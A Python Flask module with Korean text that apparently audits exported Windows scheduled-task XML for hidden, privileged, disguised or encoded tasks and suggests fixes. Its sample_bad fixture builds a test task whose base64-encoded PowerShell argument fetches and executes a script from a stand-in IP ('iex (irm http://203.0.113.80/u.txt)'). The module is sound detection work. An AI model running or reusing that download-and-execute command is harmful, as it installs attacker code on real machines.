"""윈도우 예약 작업 살펴보기: 내보낸 XML에서 숨긴 작업, 관리자 권한, 아무나 고칠 수 있는 자리의 프로그램, 숨긴 명령을 찾는다.

명령 자체의 판정은 저절로 실행되는 것 살펴보기(startup_tool)와 같은 것을 쓰고, 여기서는 그 목록에 없는 숨김, 권한, 시작 조건을 함께 본다.
이 사이트가 컴퓨터를 직접 읽지 않는다. 넣은 파일은 저장하지 않고, 아무것도 실행하거나 끄지 않는다.
"""

import base64
import re
from dataclasses import dataclass, field
from xml.etree import ElementTree

from flask import render_template, request

from lab.command_tool import INVISIBLE, covered
from lab.pcap_base import SEVERITY_ORDER, clean
from lab.sent import sent_text
from lab.ssh_tool import Finding
from lab.startup_tool import HOME, SHAKY, SYSTEM, Item, judge

HIGH, MIDDLE, LOW = "높음", "중간", "낮음"
# -enc 뒤의 값은 짧아도 글자로 적힌 명령이라, 화면에는 풀린 판정만 보여 준다
ENCODED_ARG = re.compile(r"(\s[-/](?:e|ec|enc|encodedcommand)\s{1,5})[^\s\"']{1,4000}", re.I)


def safe(text):
    return covered(ENCODED_ARG.sub(lambda m: m[1] + "****", text))
MAX_TEXT, MAX_TASKS, MAX_ONE, MAX_LISTED, MAX_ROWS = 10_000_000, 2000, 200_000, 12, 400
SPACE = "schemas.microsoft.com/windows/2004/02/mit/task"
OPEN = re.compile(r"<Task(?=[\s>])[^<>]{0,1000}>")
NAMED = re.compile(r"<!--\s{0,10}(\\[^<>]{1,500}?)\s{0,10}-->\s{0,200}(?:<\?xml[^<>]{0,200}\?>\s{0,200})?\Z")
WINDOWS = """\
Get-ScheduledTask | ForEach-Object {
  "<!-- $($_.TaskPath)$($_.TaskName) -->"
  Export-ScheduledTask -TaskName $_.TaskName -TaskPath $_.TaskPath
} | Set-Content -Encoding UTF8 "$HOME\\Desktop\\tasks.xml"
"""
LOST = """\
$tree = 'HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Schedule\\TaskCache\\Tree'
Get-ChildItem $tree -Recurse | Where-Object { $_.GetValue('Id') -and -not $_.GetValue('SD') } | Select-Object Name
"""
ACCOUNTS = {"S-1-5-18": "SYSTEM", "S-1-5-19": "LOCAL SERVICE", "S-1-5-20": "NETWORK SERVICE", "S-1-5-32-544": "Administrators", "S-1-5-32-545": "Users", "S-1-5-4": "INTERACTIVE", "S-1-5-11": "Authenticated Users", "S-1-1-0": "Everyone"}
WEAK_ACCOUNT = re.compile(r"(?:NT AUTHORITY\\)?(?:LOCAL ?SERVICE|NETWORK ?SERVICE)", re.I)
TRIGGERS = {"BootTrigger": "컴퓨터를 켤 때", "LogonTrigger": "로그인할 때", "IdleTrigger": "쉬고 있을 때", "TimeTrigger": "정한 시각", "CalendarTrigger": "정한 날짜마다", "EventTrigger": "정한 이벤트가 기록될 때", "RegistrationTrigger": "작업을 등록하자마자", "SessionStateChangeTrigger": "화면을 잠그거나 풀 때"}
# 관리자 권한의 작업이 이런 자리의 파일을 쓰면, 그 파일을 바꾼 사람이 관리자가 된다
PROFILE = re.compile(r"(?:[a-z]:\\users\\(?!public\\)[^\\\"/<>|]{1,100}\\|%(?:userprofile|appdata|localappdata|homepath)%\\|\$env:(?:userprofile|appdata|localappdata)\\)[^\"<>|]{0,300}", re.I)
LOOSE = re.compile(r"(?:%programdata%|%allusersprofile%|[a-z]:\\programdata)\\(?!microsoft\\)[^\"<>|]{1,300}|(?:%systemdrive%|(?<![\w:])c:)\\(?!windows\\|winnt\\|program files(?: \(x86\))?\\|progra~\d\\|programdata\\|users\\|perflogs\\|temp\\|tmp\\)[^\\\"<>|%]{1,100}\\[^\"<>|]{1,300}", re.I)
SHARE = re.compile(r"(?<![\w\\])\\\\(?![?.]\\)[\w.-]{1,100}(?:@\w{1,10}){0,2}\\[^\"<>|\s]{1,300}")
MICROSOFT_PLACE = re.compile(r"\"?(?:%(?:programfiles(?:\(x86\))?|programw6432|commonprogramfiles)%\\|[a-z]:\\program files(?: \(x86\))?\\|(?:%programdata%|[a-z]:\\programdata)\\microsoft\\)", re.I)
ACE = re.compile(r"\((X?[AD]);([A-Z]{0,20});([A-Z]{0,40}|0x[0-9a-f]{1,8});[^;()]{0,60};[^;()]{0,60};([A-Z]{2}|S-[\d-]{1,100})(?:;[^()]{0,200})?\)", re.I)
MANY = {"WD", "BU", "AU", "IU", "BG", "AN", "S-1-1-0", "S-1-5-11", "S-1-5-4", "S-1-5-32-545"}
WRITES = 0x000D0116 | 0x50000000  # 쓰기, 지우기, 권한과 주인 바꾸기, 모든 권한
READS = 0x00020001 | 0x90000000  # 내용과 권한 읽기, 모든 권한


@dataclass
class Task:
    name: str = ""
    author: str = ""
    date: str = ""
    user: str = ""
    logon: str = ""
    highest: bool = False
    hidden: bool = False
    enabled: bool = True
    descriptor: str = ""
    triggers: list = field(default_factory=list)
    actions: list = field(default_factory=list)  # (종류, 명령, 시작 폴더)

    @property
    def high(self):
        """관리자 권한이 필요한 일을 할 수 있는가. 서비스용 계정은 HighestAvailable이어도 관리자가 아니다."""
        return bool(SYSTEM.fullmatch(self.user)) or self.highest and not WEAK_ACCOUNT.fullmatch(self.user)

    @property
    def microsoft(self):
        return self.name.lower().startswith("\\microsoft\\")

    def proof(self, command=""):
        return clean(self.name, 120) + (f"  →  {clean(covered(command[:20_000]), 300)}" if command else "")


@dataclass
class Looked:
    tasks: list
    findings: list
    odd: set
    rows: list
    notes: list


def short(node):
    return node.tag.rsplit("}", 1)[-1] if isinstance(node.tag, str) else ""


def child(node, *names):
    """이름 공간과 관계없이 차례로 내려간 마디. 없으면 None."""
    for name in names:
        node = next((c for c in node if short(c) == name), None) if node is not None else None
    return node


def words(node, *names):
    node = child(node, *names)
    return (node.text or "").strip() if node is not None else ""


def truth(value, usual):
    return value.lower() in ("true", "1") if value else usual


def every(value):
    """PT5M 같은 되풀이 간격을 우리말로."""
    m = re.fullmatch(r"P(?:(\d{1,5})D)?(?:T(?:(\d{1,5})H)?(?:(\d{1,6})M)?(?:(\d{1,7})S)?)?", value)
    return " ".join(f"{int(n)}{unit}" for n, unit in zip(m.groups(), ("일", "시간", "분", "초")) if n) if m else ""


def read_one(root, name):
    task = Task(name=words(root, "RegistrationInfo", "URI") or name)
    task.author, task.date = words(root, "RegistrationInfo", "Author"), words(root, "RegistrationInfo", "Date")
    task.descriptor = words(root, "RegistrationInfo", "SecurityDescriptor")
    actions, people = child(root, "Actions"), child(root, "Principals")
    context = actions.get("Context") if actions is not None else None
    people = [p for p in people if short(p) == "Principal"] if people is not None else []
    who = next((p for p in people if p.get("id") == context), people[0] if people else None)
    if who is not None:
        account = words(who, "UserId") or words(who, "GroupId")
        task.user = ACCOUNTS.get(account.upper(), account)
        task.logon, task.highest = words(who, "LogonType"), words(who, "RunLevel").lower() == "highestavailable"
    task.hidden, task.enabled = truth(words(root, "Settings", "Hidden"), False), truth(words(root, "Settings", "Enabled"), True)
    for node in list(child(root, "Triggers") if child(root, "Triggers") is not None else ())[:20]:
        kind = TRIGGERS.get(short(node), "그 밖의 조건")
        again = every(words(node, "Repetition", "Interval"))
        if truth(words(node, "Enabled"), True):
            task.triggers.append(kind + (f"({again}마다 되풀이)" if again else ""))
    for node in list(actions if actions is not None else ())[:50]:
        if short(node) == "Exec":
            command = f"{words(node, 'Command')} {words(node, 'Arguments')}".strip()
            if command:
                task.actions.append(("Exec", command[:20_000], words(node, "WorkingDirectory")[:1000]))
        elif short(node) == "ComHandler":
            task.actions.append(("ComHandler", words(node, "ClassId")[:100], ""))
    return task


def read_tasks(text):
    """([Task], 읽지 못한 개수, 다 읽지 않았는지). XML 선언이 되풀이되거나 뿌리가 여럿인 출력도 있어, 작업마다 잘라서 읽는다."""
    tasks, broken, at = [], 0, 0
    while m := OPEN.search(text, at):
        if len(tasks) >= MAX_TASKS:
            return tasks, broken, True
        end = text.find("</Task>", m.end())
        if end < 0:
            broken += 1
            break
        at = end + len("</Task>")
        name = NAMED.search(text[max(0, m.start() - 1000):m.start()])
        try:
            if at - m.start() > MAX_ONE:
                raise ValueError
            # 잘라 낸 조각에는 DTD가 올 수 없어 개체가 풀리지 않는다
            tasks.append(read_one(ElementTree.fromstring(text[m.start():at]), name[1] if name else ""))
        except (ElementTree.ParseError, ValueError, RecursionError):
            broken += 1
    for no, task in enumerate(tasks, 1):
        task.name = task.name or f"이름 없는 작업 {no}"
    return tasks, broken, False


def allows(value, mask, names):
    """SDDL의 권한이 mask의 비트나 names의 두 글자를 담고 있는가."""
    if value.lower().startswith("0x"):
        return bool(int(value, 16) & mask)
    return bool({value[i:i + 2].upper() for i in range(0, len(value), 2)} & names)


def rights(value):
    return allows(value, WRITES, {"FA", "GA", "FW", "GW", "WD", "WO", "SD"})


def reads(value):
    return allows(value, READS, {"FA", "GA", "FR", "GR", "RC", "CC"})


def risky_place(task, command, folder):
    """관리자 권한의 작업이 쓰는, 다른 사람이 고칠 수 있을 자리. (심각도, 경로)"""
    for text in (command, folder.rstrip("\\") + "\\" if folder else ""):
        if m := PROFILE.search(text):
            return HIGH, m[0]
        if m := SHARE.search(text) or LOOSE.search(text):
            return MIDDLE, m[0]
    return None


def look_task(task):
    """[(심각도, 제목, 근거, 까닭, 할 일)]"""
    out, bad = [], False

    def add(severity, title, proof, why, fix):
        # 꺼 둔 작업은 지금 실행되지 않는다
        out.append((severity if task.enabled else LOW, title, proof + ("" if task.enabled else "  (꺼져 있음)"), why, fix))

    ask = "직접 깔았거나 회사가 깐 프로그램인지 확인합니다. 모르는 것이면 작업을 끄고(`Disable-ScheduledTask`), 적힌 파일을 백신으로 검사합니다."
    for kind, command, folder in task.actions:
        if kind == "ComHandler":
            if not task.microsoft:
                add(MIDDLE, "프로그램 이름 대신 번호만 적힘", task.proof(command), "이 작업은 파일이 아니라 등록된 부품(COM)을 번호로 부릅니다. 윈도우의 작업에는 흔하지만, 다른 회사의 작업에서는 무엇이 실행되는지 목록만 보고 알 수 없습니다.",
                    "레지스트리의 `HKEY_CLASSES_ROOT\\CLSID\\{번호}\\InprocServer32`에 적힌 파일이 무엇인지 봅니다.")
            continue
        for i in judge(Item("예약 작업", task.name, command, "SYSTEM" if task.high else task.user)):
            bad = bad or i.severity != LOW
            add(i.severity, i.title, f"{clean(task.name, 120)}  →  {i.source}", i.why, ask)
        if task.high and not SHAKY.search(command) and (found := risky_place(task, command, folder)):
            severity, path = found
            bad = True
            if severity == HIGH:
                add(HIGH, "관리자 권한인데 사용자 폴더의 파일을 실행함", task.proof(path), "사용자 폴더의 파일은 그 사용자가, 그리고 그 사용자가 실행한 모든 프로그램이 바꿀 수 있습니다. 파일을 바꿔 두면 다음에 이 작업이 돌 때 **관리자 권한으로 실행됩니다.** '이 앱이 변경하도록 허용하시겠어요?' 창도 나오지 않습니다.",
                    "프로그램을 `C:\\Program Files` 아래로 옮기고 작업의 경로를 고칩니다. 관리자 권한이 필요 없는 일이면 '가장 높은 수준의 권한으로 실행'을 끕니다.")
            else:
                add(MIDDLE, "관리자 권한인데 고칠 수 있는 사람이 많을 자리의 파일을 씀", task.proof(path), "`C:\\` 바로 아래에 만든 폴더와 `ProgramData`는 따로 막지 않으면 보통 사용자도 파일을 넣거나 바꿀 수 있고, 공유 폴더의 파일은 그 서버에서 바뀝니다. 실제 권한은 이 파일에 적혀 있지 않습니다.",
                    "`icacls \"폴더\"`로 `Users`나 `Authenticated Users`에게 쓰기(`M`, `W`, `F`)가 있는지 봅니다. 있으면 빼거나 `C:\\Program Files` 아래로 옮깁니다.")
        if "****" in (hid := safe(command)) and "****" not in command:
            add(MIDDLE, "명령에 비밀번호나 열쇠가 적혀 있음", f"{clean(task.name, 120)}  →  {clean(hid, 300)}", "작업을 볼 수 있는 계정이면 누구나 읽습니다. 실행하는 동안에는 작업 관리자에도 그대로 나옵니다.", "비밀 값은 자격 증명 관리자나 권한을 좁힌 파일에 두고 프로그램이 읽게 합니다. 적혀 있던 값은 새로 바꿉니다.")
        if task.name.lower().startswith("\\microsoft\\windows\\") and ("\\" in command.split(" ")[0] or ":" in command[:4]) and not HOME.match(command) and not MICROSOFT_PLACE.match(command):
            bad = True
            add(MIDDLE, "윈도우의 작업들 사이에 낀 다른 프로그램", task.proof(command), "`\\Microsoft\\Windows\\`에는 윈도우의 작업이 수백 개 있어, 하나를 더 끼워 넣어도 눈에 띄지 않습니다. 이 작업의 프로그램은 윈도우의 폴더에 있지 않습니다.", ask)
    if INVISIBLE.search(task.name) or re.search(r"\\\s|\s(?:\\|$)|\s{5}", task.name):
        bad = True
        add(HIGH, "작업의 이름에 보이지 않는 글자가 있음", clean(INVISIBLE.sub("□", task.name), 120), "비어 보이거나 다른 작업과 똑같아 보이게 지은 이름입니다. 실수로 만들기는 어렵습니다.", ask)
    if task.hidden and not task.microsoft:
        add(HIGH if bad else MIDDLE, "숨긴 작업", task.proof(task.actions[0][1] if task.actions else ""), "작업 스케줄러는 이 작업을 평소에 보여 주지 않습니다. 업데이트 프로그램이 번거롭지 않게 숨기기도 하지만, 악성코드가 들키지 않으려고 쓰는 칸이기도 합니다."
            + (" **이 작업은 위에서 다른 문제도 함께 나왔습니다.**" if bad else ""), "작업 스케줄러의 '보기'에서 '숨겨진 작업 표시'를 켜고 확인합니다. " + ask)
    rules = ACE.findall(task.descriptor[:20_000])
    if any(kind.upper().endswith("D") and "IO" not in flags.upper() and reads(what) for kind, flags, what, _who in rules):
        add(HIGH, "작업을 보지 못하게 권한으로 막음", f"{clean(task.name, 120)}  →  {clean(task.descriptor, 200)}", "읽기를 거부하는 줄이 있으면 관리자에게도 작업 스케줄러와 `schtasks`의 목록에 나오지 않습니다. 정상 프로그램이 거부 줄을 넣는 일은 드뭅니다.", ask)
    if task.high and any(kind.upper().endswith("A") and "IO" not in flags.upper() and who.upper() in MANY and rights(what) for kind, flags, what, who in rules):
        add(LOW if task.microsoft else MIDDLE, "관리자 권한의 작업을 누구나 시작하거나 바꿀 수 있음", f"{clean(task.name, 120)}  →  {clean(task.descriptor, 200)}", "보통 사용자에게 작업의 쓰기 권한까지 열려 있습니다. 원하는 때에 관리자 권한의 프로그램을 시작할 수 있어, 그 프로그램의 작은 빈틈이 권한을 얻는 길이 됩니다.", "작업을 만든 프로그램을 최신판으로 올립니다. 직접 만든 작업이면 권한을 지정하지 않고 다시 등록합니다.")
    return out


def look_tasks(text):
    text = text[:MAX_TEXT].replace("\0", "")
    tasks, broken, more = read_tasks(text)
    if not tasks:
        return None
    grouped, odd = {}, set()
    for no, task in enumerate(tasks):
        for severity, title, proof, why, fix in look_task(task):
            grouped.setdefault((title, severity), (why, fix, []))[2].append(proof)
            if severity != LOW:
                odd.add(no)
    high = [t for t in tasks if t.high and t.enabled and not t.microsoft]
    if high:
        grouped["관리자 권한으로 실행되는 작업", LOW] = ("이 권한이 있으면 컴퓨터의 모든 파일과 설정을 바꿀 수 있습니다. 백신이나 업데이트 프로그램에는 필요하므로 그것만으로 나쁜 것은 아닙니다. 수가 적을수록 지키기 쉽습니다. `\\Microsoft\\` 아래의 작업은 세지 않았습니다.",
                                               "하나씩 무슨 프로그램인지 확인하고, 관리자 권한이 필요 없는 것은 '가장 높은 수준의 권한으로 실행'을 끕니다. 지운 프로그램의 작업이 남아 있으면 지웁니다.", [t.proof(t.actions[0][1] if t.actions else "") + f"  (권한 {clean(t.user, 40) or '모름'})" for t in high])
    kept = [t for t in tasks if t.logon.lower() in ("password", "interactivetokenorpassword") and t.enabled and not t.microsoft and not SYSTEM.fullmatch(t.user) and not WEAK_ACCOUNT.fullmatch(t.user)]
    if kept:
        grouped["비밀번호를 저장해 둔 작업", LOW] = ("로그인하지 않아도 돌도록 윈도우가 이 계정의 비밀번호를 보관합니다. 컴퓨터의 관리자 권한을 얻은 사람은 꺼낼 수 있어, **도메인 관리자처럼 다른 컴퓨터에서도 힘이 센 계정이면 위험이 번집니다.**",
                                            "이 컴퓨터에서만 쓰는 권한이 작은 계정이나 관리형 서비스 계정(gMSA)으로 바꿉니다.", [clean(t.name, 120) + f"  (계정 {clean(t.user, 60) or '모름'})" for t in kept])
    findings = []
    for (title, severity), (why, fix, proof) in grouped.items():
        proof = list(dict.fromkeys(safe(p) for p in proof))
        findings.append(Finding(severity, title, proof[:MAX_LISTED] + ([f"… 그 밖에 {len(proof) - MAX_LISTED}개"] if len(proof) > MAX_LISTED else []), why, fix))
    findings.sort(key=lambda f: SEVERITY_ORDER.index(f.severity))
    order = sorted(range(len(tasks)), key=lambda n: (n not in odd, tasks[n].microsoft, not tasks[n].high))
    rows = []
    for n in order[:MAX_ROWS]:
        t = tasks[n]
        marks = [w for w, on in (("숨김", t.hidden), ("관리자 권한", t.high), ("꺼짐", not t.enabled)) if on]
        rows.append((clean(safe(t.name), 120), " / ".join(clean(safe(c), 200) for _k, c, _f in t.actions[:5]) or "없음", ", ".join(dict.fromkeys(t.triggers)) or "저절로 시작하지 않음", clean(safe(t.user), 60) or "모름", ", ".join(marks), clean(safe(t.author), 60)))
    notes = []
    if broken:
        notes.append(f"작업 {broken}개는 XML이 잘렸거나 깨져 있어 읽지 못했습니다. 읽지 못한 작업은 판정하지 않았습니다.")
    if more:
        notes.append(f"작업이 많아 처음 {MAX_TASKS}개만 봤습니다.")
    if sum(t.microsoft and t.hidden for t in tasks):
        notes.append(f"`\\Microsoft\\` 아래에도 숨긴 작업이 {sum(t.microsoft and t.hidden for t in tasks)}개 있습니다. 윈도우가 원래 숨겨 두는 것이 많아 숨겼다는 것만으로는 알리지 않습니다.")
    return Looked(tasks, findings, odd, rows, notes)


def is_tasks(text):
    head = text[:200_000].lstrip("\ufeff \r\n\t")
    return head.startswith("<") and SPACE in head and bool(OPEN.search(head)) and "<Actions" in text[:400_000]


def make_task(name, command, arguments="", user="S-1-5-18", highest=False, hidden=False, trigger="LogonTrigger", interval="", logon="", author="", descriptor="", folder=""):
    """예제와 테스트에 쓸 작업 하나. Export-ScheduledTask의 모양을 따른다."""
    def put(tag, value):
        value = str(value).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
        return f"<{tag}>{value}</{tag}>" if value else ""
    again = f"<Repetition>{put('Interval', interval)}</Repetition>" if interval else ""
    return f"""<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://{SPACE}">
  <RegistrationInfo>{put("Author", author)}{put("SecurityDescriptor", descriptor)}{put("URI", name)}</RegistrationInfo>
  <Triggers><{trigger}>{again}<Enabled>true</Enabled></{trigger}></Triggers>
  <Principals><Principal id="Author">{put("UserId", user)}{put("LogonType", logon)}{put("RunLevel", "HighestAvailable" if highest else "LeastPrivilege")}</Principal></Principals>
  <Settings><Hidden>{str(hidden).lower()}</Hidden><Enabled>true</Enabled></Settings>
  <Actions Context="Author"><Exec>{put("Command", command)}{put("Arguments", arguments)}{put("WorkingDirectory", folder)}</Exec></Actions>
</Task>
"""


USUAL = [
    ("\\Microsoft\\Windows\\Defrag\\ScheduledDefrag", "%windir%\\system32\\defrag.exe", "-c -h -k -g -$", {}),
    ("\\GoogleUpdaterTaskSystem", "C:\\Program Files (x86)\\Google\\GoogleUpdater\\updater.exe", "--wake --system", {"interval": "PT1H"}),
    ("\\OneDrive Standalone Update Task", "%localappdata%\\Microsoft\\OneDrive\\OneDriveStandaloneUpdater.exe", "", {"user": "DESKTOP\\mina", "logon": "InteractiveToken"}),
]


def sample_bad():
    hidden = base64.b64encode("iex (irm http://203.0.113.80/u.txt)".encode("utf-16-le")).decode()
    return "".join(make_task(name, command, arguments, **more) for name, command, arguments, more in [
        *USUAL,
        ("\\Microsoft\\Windows\\Shell\\FamilySafetySync", "C:\\Users\\Public\\Libraries\\sync.exe", "", {"hidden": True, "interval": "PT5M"}),
        ("\\OneDrive Sync", "powershell.exe", "-w hidden -nop -enc " + hidden, {"user": "DESKTOP\\mina", "hidden": True, "logon": "InteractiveToken"}),
        ("\\매장 백업", "C:\\Users\\mina\\backup\\run.bat", "", {"user": "DESKTOP\\mina", "highest": True, "logon": "Password", "trigger": "CalendarTrigger"}),
        ("\\프린터 점검", "C:\\Tools\\printer\\check.exe", "", {"trigger": "BootTrigger"}),
    ])


def sample_good():
    return "".join(make_task(name, command, arguments, **more) for name, command, arguments, more in USUAL)


SAMPLES = {"bad": ("끼어든 작업이 있는 컴퓨터", sample_bad), "good": ("멀쩡한 컴퓨터", sample_good)}


def register(app):
    @app.route("/tools/tasks", methods=["GET", "POST"])
    def task_tool():
        looked = error = None
        if request.method == "POST":
            sample = SAMPLES.get(request.form.get("sample", ""))
            looked = look_tasks(sample[1]() if sample else sent_text())
            if not looked:
                error = "예약 작업의 XML을 찾지 못했습니다. `<Task`부터 `</Task>`까지 들어 있는지 확인해 주세요. 표로 뽑은 목록이라면 '저절로 실행되는 것 살펴보기'에 넣어 주세요."
        return render_template("task_tool.html", looked=looked, error=error, samples=SAMPLES, windows=WINDOWS, lost=LOST)
